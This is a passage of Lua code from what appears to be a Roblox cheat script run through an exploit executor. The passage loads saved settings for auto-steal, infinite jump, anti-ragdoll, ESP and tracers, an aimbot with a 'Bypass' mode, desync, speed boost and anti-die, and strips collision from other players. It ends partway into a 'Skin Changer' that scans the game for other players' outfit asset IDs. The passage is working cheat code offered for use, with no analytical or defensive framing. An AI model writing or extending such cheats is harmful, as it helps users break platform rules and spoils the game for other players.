		Steal.StealRadius=cfg.grabRadius; UI.radValBtn.Text=tostring(cfg.grabRadius)
	end
	if cfg.delayRadius and type(cfg.delayRadius)=="number" and cfg.delayRadius>=1 and cfg.delayRadius<=40 then
		Steal.DelayRadius=cfg.delayRadius; if delayRadiusBox then delayRadiusBox.Text=tostring(cfg.delayRadius) end
	end
	if cfg.stopTime and type(cfg.stopTime)=="number" and cfg.stopTime>=0.05 and cfg.stopTime<=1.29 then
		Steal.StopTime=cfg.stopTime; if stopTimeBox then stopTimeBox.Text=tostring(cfg.stopTime) end
	end
	if cfg.stopEnabled~=nil then
		Steal.StopEnabled=cfg.stopEnabled and true or false
		if setStopTime then setStopTime(Steal.StopEnabled) end
	end
	if cfg.stealMode == "Semi" or cfg.stealMode == "Normal" then
		Steal.mode = cfg.stealMode
		State.stealMode = cfg.stealMode
		if UI.stealModeBtn then UI.stealModeBtn.Text = "Steal Mode: "..Steal.mode end
	end
	if cfg.semiRadius and type(cfg.semiRadius)=="number" and cfg.semiRadius>0 then
		Steal.semiRadius = cfg.semiRadius
		State.semiRadius = cfg.semiRadius
		if UI.semiRadiusBox then UI.semiRadiusBox.Text = tostring(cfg.semiRadius) end
	end
	if cfg.autoStealEnabled then Steal.AutoStealEnabled=true; setInstaGrab(true); pcall(startAutoSteal) end
	if cfg.infJump      then State.infJumpEnabled=true; setInfJump(true) end
	if cfg.infJumpMode=="hold" or cfg.infJumpMode=="single" then
		State.infJumpMode=cfg.infJumpMode
		if infJumpModeBtn then infJumpModeBtn.Text=State.infJumpMode=="hold" and "Jump Mode: Hold" or "Jump Mode: Single" end
	end
	if cfg.antiRagdollMode=="V1" or cfg.antiRagdollMode=="V2" then State.antiRagdollMode=cfg.antiRagdollMode; if antiRagModeBtn then antiRagModeBtn.Text="Ragdoll Mode: "..cfg.antiRagdollMode end end
	if cfg.antiRagdoll  then State.antiRagdollEnabled=true; setAntiRag(true); startAntiRagdoll() end
	if cfg.fpsBoost     then State.fpsBoostEnabled=true; setFps(true); applyFPSBoost() end
	if cfg.advancedFpsOptimizer then
		State.advancedFpsOptimizerEnabled=true
		if setAdvancedFpsOptimizer then setAdvancedFpsOptimizer(true) else enableAdvancedFpsOptimizer() end
	end
	if cfg.medusaCounter then State.medusaCounterEnabled=true; setMedusaCounter(true); setupMedusaCounter(LP.Character) end
	if cfg.batCounter then State.batCounterEnabled=true; if setBatCounter then setBatCounter(true) end; startBatCounter() end
	if cfg.espEnabled then State.espEnabled=true; if setEsp then setEsp(true) end; State:ensureEspLoop() end
	if cfg.tracerEnabled then State.tracerEnabled=true; if setTracer then setTracer(true) end; State:ensureEspLoop() end
	if cfg.autoTPHeight and type(cfg.autoTPHeight)=="number" then State.autoTPHeight=cfg.autoTPHeight; if UI.autoTPHeightBox then UI.autoTPHeightBox.Text=tostring(cfg.autoTPHeight) end end
	if cfg.autoTPEnabled then State.autoTPEnabled=true; if setAutoTP then setAutoTP(true) end; startAutoTP() end
	if cfg.mobileButtonsEnabled ~= nil then
		State.mobileButtonsEnabled=cfg.mobileButtonsEnabled
		if setMobButtons then setMobButtons(State.mobileButtonsEnabled) end
	end
	if cfg.mobileButtonsSize and type(cfg.mobileButtonsSize)=="number" then State.mobileButtonsSize=cfg.mobileButtonsSize end
	if cfg.circleButtonsEnabled ~= nil then
		State.circleButtonsEnabled=cfg.circleButtonsEnabled
		if setCircleButtons then setCircleButtons(State.circleButtonsEnabled) end
	end
	if cfg.perButtonDragEnabled ~= nil then
		State.perButtonDragEnabled=cfg.perButtonDragEnabled
		if setPerButtonDrag then setPerButtonDrag(State.perButtonDragEnabled) end
	end
	if cfg.mobileButtonsLocked ~= nil then
		State.mobileButtonsLocked=cfg.mobileButtonsLocked==true
		if State.setButtonLock then State.setButtonLock(State.mobileButtonsLocked) end
	end
	if State.mobileButtonsEnabled then buildMobileButtons() else destroyMobileButtons() end
	if cfg.dropBrainrotKey and Enum.KeyCode[cfg.dropBrainrotKey] then Keys.dropBrainrot=Enum.KeyCode[cfg.dropBrainrotKey]; if dropBrainrotKeyBtn then dropBrainrotKeyBtn.Text=State.Controller.displayName(Keys.dropBrainrot) end end
	if cfg.guiHideKey  and Enum.KeyCode[cfg.guiHideKey]  then Keys.guiHide=Enum.KeyCode[cfg.guiHideKey]; if guiHideKeyBtn then guiHideKeyBtn.Text=State.Controller.displayName(Keys.guiHide) end end
	if cfg.tpDownKey   and Enum.KeyCode[cfg.tpDownKey]   then Keys.tpDown=Enum.KeyCode[cfg.tpDownKey]; if tpDownKeyBtn then tpDownKeyBtn.Text=State.Controller.displayName(Keys.tpDown) end end
	if cfg.bodyLockRange and type(cfg.bodyLockRange)=="number" then
		State.bodyLockRange=cfg.bodyLockRange
		if bodyLockRangeBox then bodyLockRangeBox.Text=tostring(cfg.bodyLockRange) end
	end
	if cfg.bodyLockEnabled then
		State.bodyLockEnabled=true
		if bodyLockSetVisual then bodyLockSetVisual(true) end
		startBodyLock()
	end
	if cfg.animEnabled then
		State.animEnabled=true; if setAnimToggle then setAnimToggle(true) end
		task.spawn(function()
			task.wait(0.5)
			if animHeartbeatConn then animHeartbeatConn:Disconnect(); animHeartbeatConn=nil end
			local c=LP.Character; if c then saveOriginalAnims(c) end
			startAnimToggle(); if c then applyAnimPack(c) end
		end)
	end
	if cfg.rembembiAnimEnabled then
		State.rembembiAnimEnabled=true
		if setRembembiToggle then setRembembiToggle(true) end
		task.spawn(function() task.wait(0.5); startRembembiAnim() end)
	end
	if cfg.zombieModeEnabled then
		State.zombieModeEnabled=true
		if setZombieToggle then setZombieToggle(true) end
		task.spawn(function() task.wait(0.5); startZombieMode() end)
	end
	if cfg.unwalkEnabled then
		if setUnwalkToggle then setUnwalkToggle(true) end
		task.spawn(function() task.wait(0.5); State.unwalkEnabled=false; startUnwalk() end)
	end
	if cfg.burstNormalSpeed and type(cfg.burstNormalSpeed)=="number" then
		State.burstNormalSpeed=cfg.burstNormalSpeed; if burstNormalBox then burstNormalBox.Text=tostring(cfg.burstNormalSpeed) end
	end
	if cfg.burstCarrySpeed and type(cfg.burstCarrySpeed)=="number" then
		State.burstCarrySpeed=cfg.burstCarrySpeed; if burstCarryBox then burstCarryBox.Text=tostring(cfg.burstCarrySpeed) end
	end
	if cfg.burstKey and Enum.KeyCode[cfg.burstKey] then
		Keys.burst=Enum.KeyCode[cfg.burstKey]; if burstKeyBtn then burstKeyBtn.Text=State.Controller.displayName(Keys.burst) end
	end
	if cfg.aimbotMode=="Normal" or cfg.aimbotMode=="Bypass" or cfg.aimbotMode=="Circle" then
		State.aimbotMode=cfg.aimbotMode
		if aimbotModeBtn then aimbotModeBtn.Text="Aimbot Mode: "..State.aimbotMode end
	end
	if cfg.autoBatSpeed and type(cfg.autoBatSpeed)=="number" then
		State.autoBatSpeed=cfg.autoBatSpeed; if autoBatSpeedBox then autoBatSpeedBox.Text=tostring(cfg.autoBatSpeed) end
	end
	if cfg.stealDuration and type(cfg.stealDuration)=="number" and cfg.stealDuration>=0.1 and cfg.stealDuration<=10 then
		Steal.StealDuration=cfg.stealDuration; if stealDurationBox then stealDurationBox.Text=tostring(cfg.stealDuration) end
	end
	if type(cfg.stretchFOV)=="number" and cfg.stretchFOV>=70 and cfg.stretchFOV<=180 then
		State.stretchFOV=cfg.stretchFOV
		if State.refreshStretchFovButtons then State.refreshStretchFovButtons() end
	end
	if type(cfg.normalFOV)=="number" and cfg.normalFOV>=70 and cfg.normalFOV<=180 then
		State.normalFOV=cfg.normalFOV
		if State.normalFOVBox then State.normalFOVBox.Text=tostring(State.normalFOV) end
	end
	if cfg.stretchRez then
		State.stretchRezEnabled=true
		if setStretchRez then setStretchRez(true) end
	end
	if cfg.darkMode then
		State.darkModeEnabled=true
		if setDarkMode then setDarkMode(true) end
	end
	if cfg.ultraMode then
		State.ultraModeEnabled=true
		if setUltraMode then setUltraMode(true) else enableUltraMode() end
	end
	if cfg.customFontEnabled then
		State.customFontEnabled=false
		if setCustomFont then setCustomFont(true) else task.spawn(function() task.wait(1); enableCustomFont() end) end
	end
	if cfg.skyTheme and RyukSkyPresets[cfg.skyTheme] then
		applySkyTheme(cfg.skyTheme)
		if State.skyThemeBtn then State.skyThemeBtn.Text=cfg.skyTheme end
	end
	if cfg.desyncBatEnabled then
		State.desyncBatToggled=true
		if setDesyncBat then setDesyncBat(true) end
		startDesyncBat()
	end
	if cfg.antiDesyncEnabled then
		State.antiDesyncToggled=true
		if setAntiDesync then setAntiDesync(true) end
		startAntiDesync()
	end
	if cfg.headlessEnabled then
		headlessHidden = true
		State.headlessEnabled = true
		if setHeadlessToggle then setHeadlessToggle(true) end
		task.spawn(function()
			task.wait(1)
			local char = LP.Character
			if char then
				local head = char:FindFirstChild("Head")
				if head then
					head.Transparency = 1
					head.CanCollide = false
					for _, child in ipairs(head:GetChildren()) do
						if child:IsA("Decal") then child.Transparency = 1 end
					end
				end
			end
		end)
	end
	if cfg.greenHornsEnabled then
		hornsActive = true
		State.greenHornsEnabled = true
		if setGreenHornsToggle then setGreenHornsToggle(true) end
		task.spawn(function()
			task.wait(1)
			local char = LP.Character
			if char then
				local head = char:FindFirstChild("Head")
				if head then
					local horn = Instance.new("Part")
					horn.Name = "GreenHorn"
					horn.Size = Vector3.new(1.5, 1.5, 1.5)
					horn.CanCollide = false
					horn.Anchored = false
					horn.Transparency = 0
					horn.Material = Enum.Material.SmoothPlastic
					horn.Color = Color3.fromRGB(255, 255, 255)
					horn.Parent = char
					local mesh = Instance.new("SpecialMesh")
					mesh.MeshId = "rbxassetid://" .. HORN_MESH_ID
					mesh.TextureId = "rbxassetid://" .. HORN_TEXTURE_ID
					mesh.Parent = horn
					local weld = Instance.new("Weld")
					weld.Part0 = head
					weld.Part1 = horn
					weld.C0 = CFrame.new(0, 1.2, 0)
					weld.Parent = horn
					local fireHolder = Instance.new("Part")
					fireHolder.Name = "HornFireHolder"
					fireHolder.Size = Vector3.new(0.1, 0.1, 0.1)
					fireHolder.CanCollide = false
					fireHolder.Anchored = false
					fireHolder.Transparency = 1
					fireHolder.Parent = char
					local fireWeld = Instance.new("Weld")
					fireWeld.Part0 = head
					fireWeld.Part1 = fireHolder
					fireWeld.C0 = CFrame.new(0, 1.8, 0)
					fireWeld.Parent = fireHolder
					local fire = Instance.new("Fire")
					fire.Size = 3.5
					fire.Heat = 5
					fire.Color = Color3.fromRGB(0, 255, 100)
					fire.SecondaryColor = Color3.fromRGB(0, 200, 50)
					fire.Parent = fireHolder
				end
			end
		end)
	end
	if cfg.korbloxEnabled then
		State.korbloxEnabled = true
		if setKorbloxToggle then setKorbloxToggle(true) end
		task.spawn(function()
			task.wait(1)
			if State.korbloxEnabled then
				local char = LP.Character
				if char then applyKorbloxToChar(char, true) end
			end
		end)
	end
	if cfg.toyAnimEnabled then
		State.toyAnimEnabled = true
		if setToyAnim then setToyAnim(true) end
		task.spawn(function()
			task.wait(1)
			if State.toyAnimEnabled then
				local char = LP.Character
				if char then applyToyAnim() end
			end
		end)
	end
	if cfg.ragdollCountdownEnabled then
		State.ragdollCountdownEnabled = true
		if setRagdollCountdown then setRagdollCountdown(true) end
		task.spawn(function()
			task.wait(1)
			if State.ragdollCountdownEnabled then
				_rtTimerActive = false
				startRagTimerDetection(LP.Character)
			end
		end)
	end
	if cfg.showFlyButton ~= nil then
		State.showFlyButton = cfg.showFlyButton == true
		if setShowFlyButton then setShowFlyButton(State.showFlyButton) end
	end
	if cfg.showDesyncButton ~= nil then
		State.showDesyncButton = cfg.showDesyncButton == true
		if setShowDesyncButton then setShowDesyncButton(State.showDesyncButton) end
	end
	if cfg.antiDieEnabled then
		State.antiDieEnabled = true
		if setAntiDie then setAntiDie(true) end
		task.spawn(function()
			task.wait(1)
			if State.antiDieEnabled then
				startAntiDie()
			end
		end)
	end
	if cfg.selectedAnimationPack and type(cfg.selectedAnimationPack)=="string" then
		local pack = cfg.selectedAnimationPack
		local valid = false
		for _, name in ipairs(AnimationPackList) do
			if name == pack then valid = true; break end
		end
		if valid then
			selectedAnimationPack = pack
			syncAnimationPackIndex()
			_K7SaveAnimPackFile(pack)
			task.spawn(function()
				task.wait(0.5)
				if State.instanceToken.alive then
					applySavedAnimationPackToCharacter(LP.Character)
				end
			end)
		end
	end
end

pcall(loadConfig)

if UIS.TouchEnabled then
	State.mobileButtonsEnabled=true
	if setMobButtons then setMobButtons(true) end
end
task.defer(function()
	if State.mobileButtonsEnabled then buildMobileButtons() end
end)

function setupChar(char)
	task.wait(0.1)
	if not State.instanceToken.alive then return end
	originalAnims=nil
	h=char:WaitForChild("Humanoid",5); hrp=char:WaitForChild("HumanoidRootPart",5)
	if not h or not hrp then return end
	State.lastKnownHealth=h.Health
	local head=char:FindFirstChild("Head")
		if head then
		local oldBB=head:FindFirstChild("SpeedBillboard"); if oldBB then oldBB:Destroy() end
	end
	if State.antiRagdollEnabled and not Conns.antiRag then task.wait(0.5); startAntiRagdoll() end
	if State.medusaCounterEnabled then setupMedusaCounter(char) end
	if State.animEnabled then task.wait(0.3); saveOriginalAnims(char); applyAnimPack(char) end
	if State.rembembiAnimEnabled then task.wait(0.3); startRembembiAnim() end
	if State.zombieModeEnabled then task.wait(0.3); startZombieMode() end
	if State.unwalkEnabled then State.unwalkEnabled=false; task.wait(0.3); startUnwalk() end
	if State.autoBatToggled then
		local hum2 = char:FindFirstChildOfClass("Humanoid")
		if hum2 then hum2.AutoRotate = false end
	end
	if State.ragdollCountdownEnabled then
		task.wait(0.5)
		_rtTimerActive = false
		startRagTimerDetection(char)
	end
	if headlessHidden then
		local head = char:FindFirstChild("Head")
		if head then
			head.Transparency = 1
			head.CanCollide = false
			for _, child in ipairs(head:GetChildren()) do
				if child:IsA("Decal") then child.Transparency = 1 end
			end
		end
	end
	if hornsActive then
		local head = char:FindFirstChild("Head")
		if head then
			local horn = Instance.new("Part")
			horn.Name = "GreenHorn"
			horn.Size = Vector3.new(1.5, 1.5, 1.5)
			horn.CanCollide = false
			horn.Anchored = false
			horn.Transparency = 0
			horn.Material = Enum.Material.SmoothPlastic
			horn.Color = Color3.fromRGB(255, 255, 255)
			horn.Parent = char
			local mesh = Instance.new("SpecialMesh")
			mesh.MeshId = "rbxassetid://" .. HORN_MESH_ID
			mesh.TextureId = "rbxassetid://" .. HORN_TEXTURE_ID
			mesh.Parent = horn
			local weld = Instance.new("Weld")
			weld.Part0 = head
			weld.Part1 = horn
			weld.C0 = CFrame.new(0, 1.2, 0)
			weld.Parent = horn
			local fireHolder = Instance.new("Part")
			fireHolder.Name = "HornFireHolder"
			fireHolder.Size = Vector3.new(0.1, 0.1, 0.1)
			fireHolder.CanCollide = false
			fireHolder.Anchored = false
			fireHolder.Transparency = 1
			fireHolder.Parent = char
			local fireWeld = Instance.new("Weld")
			fireWeld.Part0 = head
			fireWeld.Part1 = fireHolder
			fireWeld.C0 = CFrame.new(0, 1.8, 0)
			fireWeld.Parent = fireHolder
			local fire = Instance.new("Fire")
			fire.Size = 3.5
			fire.Heat = 5
			fire.Color = Color3.fromRGB(0, 255, 100)
			fire.SecondaryColor = Color3.fromRGB(0, 200, 50)
			fire.Parent = fireHolder
		end
	end
	if State.korbloxEnabled then
		applyKorbloxToChar(char, true)
	end
	if State.toyAnimEnabled then
		task.wait(0.3)
		applyToyAnim()
	end
	createStealBar(char)
	task.wait(0.2)
	setupSpeedBoost(hrp)
	if State.antiDieEnabled then
		task.wait(0.2)
		protectChar(char)
	end
	applySavedAnimationPackToCharacter(char)
end

State.trackConnection(LP.CharacterAdded:Connect(function(char)
	task.spawn(setupChar,char)
	task.delay(0.25,function()
		if not State.instanceToken.alive then return end
		if State.mobileButtonsEnabled and (not mobGuiRef or not mobGuiRef.Parent) then buildMobileButtons() end
	end)
end))
if LP.Character then task.spawn(setupChar,LP.Character) end

boostConn = RunService.Heartbeat:Connect(updateSpeedBoost)

State.trackConnection(RunService.Stepped:Connect(function()
	for _,p in ipairs(Players:GetPlayers()) do
		if p~=LP and p.Character then
			for _,part in ipairs(p.Character:GetChildren()) do
				if part:IsA("BasePart") then part.CanCollide=false end
			end
		end
	end
end))
State.trackConnection(UIS.JumpRequest:Connect(function()
	if not State.infJumpEnabled or State.infJumpMode~="single" then return end
	local char=LP.Character; if not char then return end
	local root=char:FindFirstChild("HumanoidRootPart")
	if root then root.Velocity=Vector3.new(root.Velocity.X,State.infJumpPower,root.Velocity.Z) end
end))
State.trackConnection(RunService.Heartbeat:Connect(function()
	if not State.infJumpEnabled then return end
	local char=LP.Character; if not char then return end
	local root=char:FindFirstChild("HumanoidRootPart")
	if not root then return end
	if State.infJumpMode=="hold" then
		local hum=char:FindFirstChildOfClass("Humanoid")
		if (UIS:IsKeyDown(Enum.KeyCode.Space) or (hum and hum.Jump)) and root.Velocity.Y<30 then
			root.Velocity=Vector3.new(root.Velocity.X,State.infJumpPower,root.Velocity.Z)
		end
	end
	if root.Velocity.Y<State.infJumpFallLimit then
		root.Velocity=Vector3.new(root.Velocity.X,State.infJumpFallLimit,root.Velocity.Z)
	end
end))

State.trackConnection(RunService.RenderStepped:Connect(function()
	if not (h and hrp) then return end

	if speedLbl then
		speedLbl.Text = _G.RyukStreamMode and getSpeedModeName() or string.format("%s: %.1f", getSpeedModeName(), getActiveMoveSpeed())
		speedLbl.Visible = true
		local sbb = speedLbl:FindFirstAncestorOfClass("BillboardGui")
		if sbb then sbb.Enabled = true end
	end

	for _,p in ipairs(Players:GetPlayers()) do
		if p.Character then
			local pHead = p.Character:FindFirstChild("Head")
			local pRoot = p.Character:FindFirstChild("HumanoidRootPart")
			if pHead and pRoot then
				local bb = pHead:FindFirstChild("SpeedBillboard")
				if not bb then
					bb = Instance.new("BillboardGui", pHead)
					bb.Name = "SpeedBillboard"
					bb.Size = UDim2.new(0, 140, 0, 25)
					bb.StudsOffset = Vector3.new(0, 3, 0)
					bb.AlwaysOnTop = true
					local lbl = Instance.new("TextLabel", bb)
					lbl.Size = UDim2.new(0, 140, 0, 25)
					lbl.BackgroundTransparency = 1
					lbl.TextColor3 = C.white
					lbl.Font = Enum.Font.GothamBold
					lbl.TextScaled = true
					lbl.TextStrokeTransparency = 0.65
				end
				bb.Enabled = true
				local lbl = bb:FindFirstChildOfClass("TextLabel")
				if lbl then
					local raw = Vector3.new(pRoot.Velocity.X, 0, pRoot.Velocity.Z).Magnitude
					_G.RyukSpeedSmooth = _G.RyukSpeedSmooth or setmetatable({}, {__mode="k"})
					_G.RyukSpeedShown = _G.RyukSpeedShown or setmetatable({}, {__mode="k"})
					local prev = _G.RyukSpeedSmooth[p] or raw
					local sm = prev + (raw - prev) * 0.08 -- heavy smoothing
					if raw < 0.5 and sm < 1 then sm = 0 end
					_G.RyukSpeedSmooth[p] = sm
					local shown = _G.RyukSpeedShown[p]
					if not shown or math.abs(sm - shown) >= 1 then
						shown = math.floor(sm + 0.5)
						_G.RyukSpeedShown[p] = shown
					end
					local hs = shown
					if p == LP then
						if _G.RyukStreamMode then
							lbl.Text = getSpeedModeName()
						else
							lbl.Text = string.format("%s: %s", getSpeedModeName(), tostring(getActiveMoveSpeed()))
						end
					else
						lbl.Text = string.format("%d", hs)
					end
				end
			end
		end
	end
end))

State.trackConnection(UIS.InputBegan:Connect(function(inp,gp)
	local isController=State.Controller.isGamepadInput(inp)
	if State.controllerBindListening and isController then return end
	if gp and not isController then return end
	if inp.UserInputType~=Enum.UserInputType.Keyboard and not isController then return end
	local activeKeys=isController and State.Controller.keys or Keys
	local kc=inp.KeyCode
	if kc==Enum.KeyCode.Unknown then return end
	if kc==activeKeys.tpDown then		doTpDown()
	elseif kc==activeKeys.speed then
		cycleS2SpeedMode()
	elseif kc==activeKeys.autoBat then
		if State.desyncBatToggled then
			State.desyncBatToggled=false; if setDesyncBat then setDesyncBat(false) end; if mobBtnRefs.batDesync then mobBtnRefs.batDesync(false) end; setDesyncBatEnabled(false)
		end
		State.autoBatToggled=not State.autoBatToggled; setAutoBat(State.autoBatToggled)
		if mobBtnRefs.autoBat then mobBtnRefs.autoBat(State.autoBatToggled) end
		if State.autoBatToggled then startBatAimbot() else stopBatAimbot() end
	elseif kc==activeKeys.dropBrainrot then if not State.dropEnabled then runDropBrainrot() end
	elseif kc==activeKeys.guiHide then toggleGuiVis()
	elseif kc==activeKeys.burst then
		State.setBurstMode(not State.burstActive)
	elseif kc==activeKeys.instaReset then
		doInstaReset()
	end
end))

-- ============================================================
-- SKIN CHANGER TAB (ENVY) - Full Integration
-- ============================================================
do
    local SkinChangerPage = pages["Skin Changer"]
    local scContainer = Instance.new("Frame", SkinChangerPage)
    scContainer.Size = UDim2.new(1,0,1,0)
    scContainer.BackgroundColor3 = C.void
    scContainer.BorderSizePixel = 0
    scContainer.ClipsDescendants = true
    scContainer.LayoutOrder = 1

    -- Skin Changer (Envy) - adapted to run inside scContainer
    local function buildSkinChanger(parent)
        local BG       = Color3.fromRGB(0, 0, 0)
        local CARD_BG  = Color3.fromRGB(14, 14, 14)
        local CARD_HOV = Color3.fromRGB(24, 24, 24)
        local BORDER   = Color3.fromRGB(40, 40, 40)
        local BORDER2  = Color3.fromRGB(70, 70, 70)
        local WHITE    = Color3.fromRGB(255, 255, 255)
        local DIM      = Color3.fromRGB(150, 150, 150)

        local TOGGLE_KEY = Enum.KeyCode.K

        -- ============================================================
        -- SCANNER (from Envy)
        -- ============================================================
        local ASSET_PROPS = {
            "Texture", "TextureID", "TextureId", "MeshId", "MeshID",
            "SoundId", "Image", "AnimationId", "Graphic", "ShirtTemplate",
            "PantsTemplate", "TextureBlock", "SkyboxBk", "SkyboxDn", "SkyboxFt",
            "SkyboxLf", "SkyboxRt", "SkyboxUp", "MoonTextureId", "SunTextureId",
            "HeadColor3",
            "ColorMap", "MetalnessMap", "NormalMap", "RoughnessMap",
        }
        local SCAN_ROOTS = {
            "Workspace", "ReplicatedStorage", "ReplicatedFirst", "Lighting", "SoundService",
            "StarterGui", "StarterPack", "StarterPlayer", "MaterialService", "TextChatService",
            "Chat", "Teams", "ServerStorage", "ServerScriptService",
        }
        local function isRealPlayerCharacter(model)
            if not model then return false end
            if Players:GetPlayerFromCharacter(model) then return true end
            if model:IsDescendantOf(Players) then return true end
            for _, plr in ipairs(Players:GetPlayers()) do
                if model.Name == plr.Name then return true end
                local char = plr.Character
                if char and (model == char or model:IsDescendantOf(char)) then return true end
            end
            return false
        end
        local function isPlayerOwned(inst)
            if inst:IsDescendantOf(Players) then return true end
            for _, plr in ipairs(Players:GetPlayers()) do
                local char = plr.Character
                if char and (inst == char or inst:IsDescendantOf(char)) then
                    return true
                end
            end
            local model = inst:FindFirstAncestorOfClass("Model")
            while model do
                if isRealPlayerCharacter(model) then return true end
                model = model:FindFirstAncestorOfClass("Model")
            end
            return false
        end
        local function extractId(str)
            if typeof(str) ~= "string" or str == "" then return nil end
            local id = str:match("(%d+)")
            if not id then return nil end
            if not (str:lower():find("rbxassetid") or str:lower():find("assetid") or str:lower():find("asset/")) then
                return nil
            end
            return id
        end
        local Results = {}
        local Seen = {}
        local Outfits = {}
        local OutfitLimit = 0
        local SavedOutfits = {}
        local OutfitSigs = {}
        local FavouriteSigs = {}
        local function saveFavourites()
            local favs = {}
            for sig, _ in pairs(FavouriteSigs) do table.insert(favs, sig) end
            pcall(function()
                if writefile then
                    writefile("envy_favourites.json", game:GetService("HttpService"):JSONEncode(favs))
                end
            end)
        end
        local function loadFavourites()
            pcall(function()
                if not (readfile and isfile and isfile("envy_favourites.json")) then return end
                local data = readfile("envy_favourites.json")
                if not data or data == "" then return end
                local favs = game:GetService("HttpService"):JSONDecode(data)
                for _, sig in ipairs(favs or {}) do FavouriteSigs[sig] = true end
            end)
        end
        loadFavourites()
        local EntryBySig = {}
        local function hasRigData(d)
            return type(d) == "table" and type(d.parts) == "table" and next(d.parts) ~= nil
        end
        local function outfitSignature(items, body)
            local parts = {}
            for _, it in ipairs(items or {}) do
                table.insert(parts, tostring(it.kind) .. ":" .. tostring(it.id))
            end
            table.sort(parts)
            local sig = table.concat(parts, "|")
            if body then
                local bits = {}
                for k, v in pairs(body) do
                    if type(v) == "number" then table.insert(bits, k .. "=" .. string.format("%.3f", v)) end
                end
                table.sort(bits)
                sig = sig .. "#" .. table.concat(bits, ",")
            end
            return sig
        end
        local ACC_KIND = {
            Hair = "Hair", Hat = "Hat", Face = "FaceAccessory", Neck = "Neck",
            Shoulder = "Shoulder", Front = "Front", Back = "Back", Waist = "Waist",
            Eyebrow = "Eyebrow", Eyelash = "Eyelash",
            TShirt = "LayeredTShirt", Shirt = "LayeredShirt", Pants = "LayeredPants",
            Jacket = "Jacket", Sweater = "Sweater", Shorts = "Shorts",
            LeftShoe = "LeftShoe", RightShoe = "RightShoe", DressSkirt = "DressSkirt",
        }
        local function accKind(acc)
            local ok, at = pcall(function() return acc.AccessoryType end)
            if ok and at then
                local n = tostring(at):gsub("^Enum%.AccessoryType%.", "")
                if ACC_KIND[n] then return ACC_KIND[n] end
                if n ~= "Unknown" then return n end
            end
            local low = acc.Name:lower()
            if low:find("hair") then return "Hair" end
            if low:find("hat") or low:find("cap") then return "Hat" end
            return "Accessory"
        end
        local DESC_NUM_FIELDS = {
            "Face", "Head", "Torso", "LeftArm", "RightArm", "LeftLeg", "RightLeg",
            "Shirt", "Pants", "GraphicTShirt",
            "ClimbAnimation", "FallAnimation", "IdleAnimation", "JumpAnimation",
            "RunAnimation", "SwimAnimation", "WalkAnimation", "MoodAnimation", "DeathAnimation",
        }
        local DESC_STR_FIELDS = {
            "BackAccessory", "FaceAccessory", "FrontAccessory", "HairAccessory",
            "HatAccessory", "NeckAccessory", "ShouldersAccessory", "WaistAccessory",
        }
        local DESC_SCALE_FIELDS = {
            "HeightScale", "WidthScale", "DepthScale", "HeadScale", "BodyTypeScale", "ProportionScale",
            "Height", "Width", "Depth",
        }
        local DESC_COLOR_FIELDS = {
            "HeadColor", "TorsoColor", "LeftArmColor", "RightArmColor", "LeftLegColor", "RightLegColor",
        }
        local RIG_LIMBS = {
            "Head", "Torso", "Left Arm", "Right Arm", "Left Leg", "Right Leg",
            "UpperTorso", "LowerTorso", "LeftUpperArm", "LeftLowerArm", "LeftHand",
            "RightUpperArm", "RightLowerArm", "RightHand", "LeftUpperLeg", "LeftLowerLeg",
            "LeftFoot", "RightUpperLeg", "RightLowerLeg", "RightFoot",
        }
        local LIMBS = RIG_LIMBS

        local function snapshotDescription(desc)
            if not desc then return nil end
            local snap = { nums = {}, strs = {}, scales = {}, colors = {}, accessories = nil }
            for _, f in ipairs(DESC_NUM_FIELDS) do
                local ok, v = pcall(function() return desc[f] end)
                if ok and type(v) == "number" then snap.nums[f] = v end
            end
            for _, f in ipairs(DESC_STR_FIELDS) do
                local ok, v = pcall(function() return desc[f] end)
                if ok and type(v) == "string" and v ~= "" then snap.strs[f] = v end
            end
            for _, f in ipairs(DESC_SCALE_FIELDS) do
                local ok, v = pcall(function() return desc[f] end)
                if ok and type(v) == "number" then snap.scales[f] = v end
            end
            for _, f in ipairs(DESC_COLOR_FIELDS) do
                local ok, v = pcall(function() return desc[f] end)
                if ok and typeof(v) == "Color3" then snap.colors[f] = v end
            end
            local okA, list = pcall(function() return desc:GetAccessories(true) end)
            if okA and type(list) == "table" and #list > 0 then
                local copy = {}
                for _, a in ipairs(list) do
                    table.insert(copy, {
                        AccessoryType = a.AccessoryType,
                        AssetId = a.AssetId,
                        IsLayered = a.IsLayered,
                        Order = a.Order,
                        Puffiness = a.Puffiness,
                    })
                end
                snap.accessories = copy
            end
            return snap
        end

        local function snapHasContent(snap)
            if not snap then return false end
            for _, v in pairs(snap.nums) do if v ~= 0 then return true end end
            for _, v in pairs(snap.strs) do if v ~= "" then return true end end
            if snap.accessories and #snap.accessories > 0 then return true end
            return false
        end
        local function snapshotGeometry(model)
            local geom = {}
            for _, name in ipairs(RIG_LIMBS) do
                local p = model:FindFirstChild(name)
                if p and p:IsA("BasePart") then
                    local g = {
                        color = p.Color,
                        transparency = p.Transparency,
                        material = p.Material,
                        size = p.Size,
                    }
                    if p:IsA("MeshPart") then
                        pcall(function() g.meshId = p.MeshId end)
                        pcall(function() g.textureId = p.TextureID end)
                        g.part = p
                    else
                        local sm = p:FindFirstChildOfClass("SpecialMesh")
                        if sm then
                            g.specialMesh = sm.MeshId
                            g.specialTex = sm.TextureId
                            g.specialScale = sm.Scale
                        end
                    end
                    for _, d in ipairs(p:GetChildren()) do
                        if d:IsA("Decal") or d:IsA("Texture") then
                            g.decals = g.decals or {}
                            table.insert(g.decals, { name = d.Name, face = d.Face, texture = d.Texture })
                        end
                    end
                    geom[name] = g
                end
            end
            return geom
        end

        local function readOutfit(model)
            local items, seen = {}, {}
            local function add(kind, raw, itemName)
                local id = extractId(raw)
                if not id or seen[kind .. id] then return end
                seen[kind .. id] = true
                table.insert(items, { kind = kind, id = id, name = itemName or kind })
            end

            for _, d in ipairs(model:GetDescendants()) do
                local cls = d.ClassName
                if cls == "Shirt" then
                    add("Shirt", d.ShirtTemplate, d.Name)
                elseif cls == "Pants" then
                    add("Pants", d.PantsTemplate, d.Name)
                elseif cls == "ShirtGraphic" then
                    add("TShirt", d.Graphic, d.Name)
                elseif cls == "CharacterMesh" then
                    local okm = pcall(function() return d.MeshId end)
                    if okm and d.MeshId and d.MeshId ~= 0 then
                        add("BodyPart", "rbxassetid://" .. tostring(d.MeshId), d.Name)
                    end
                elseif cls == "Accessory" or cls == "Hat" then
                    local kind = (cls == "Hat") and "Hat" or accKind(d)
                    local handle = d:FindFirstChild("Handle")
                    local meshId, texId
                    if handle then
                        local sm = handle:FindFirstChildOfClass("SpecialMesh")
                        if sm then
                            meshId, texId = extractId(sm.MeshId), extractId(sm.TextureId)
